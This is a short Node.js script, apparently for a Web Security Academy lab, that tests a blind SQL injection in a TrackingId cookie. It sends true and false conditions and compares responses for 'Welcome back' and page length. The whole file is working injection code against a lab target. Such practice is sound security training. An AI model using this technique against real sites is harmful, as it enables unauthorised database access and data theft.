
const readline = require("readline");

const rl = readline.createInterface({
  input: process.stdin,
  output: process.stdout
});

const url = "https://0a8b009b043868ad816de3d40082009d.web-security-academy.net/";
const trackingId = "xhojAp6170Pm6tDm";

async function main() {
  const session = (await new Promise(resolve =>
    rl.question("Cookie session: ", resolve)
  )).trim();

  async function probar(condicion) {
    const payload = trackingId + "' AND " + condicion;

    const response = await fetch(url, {
      headers: {
        Cookie: `TrackingId=${payload}; session=${session}`,
        "Cache-Control": "no-cache"
      },
      redirect: "follow"
    });

    const html = await response.text();

    return {
      status: response.status,
      bienvenida: html.includes("Welcome back"),
      longitud: html.length
    };
  }

  console.log("\nPrueba 1: condición verdadera");
  console.log(await probar("'1'='1"));

  console.log("\nPrueba 2: condición falsa");
  console.log(await probar("'1'='2"));

  rl.close();
}

main().catch(console.error);
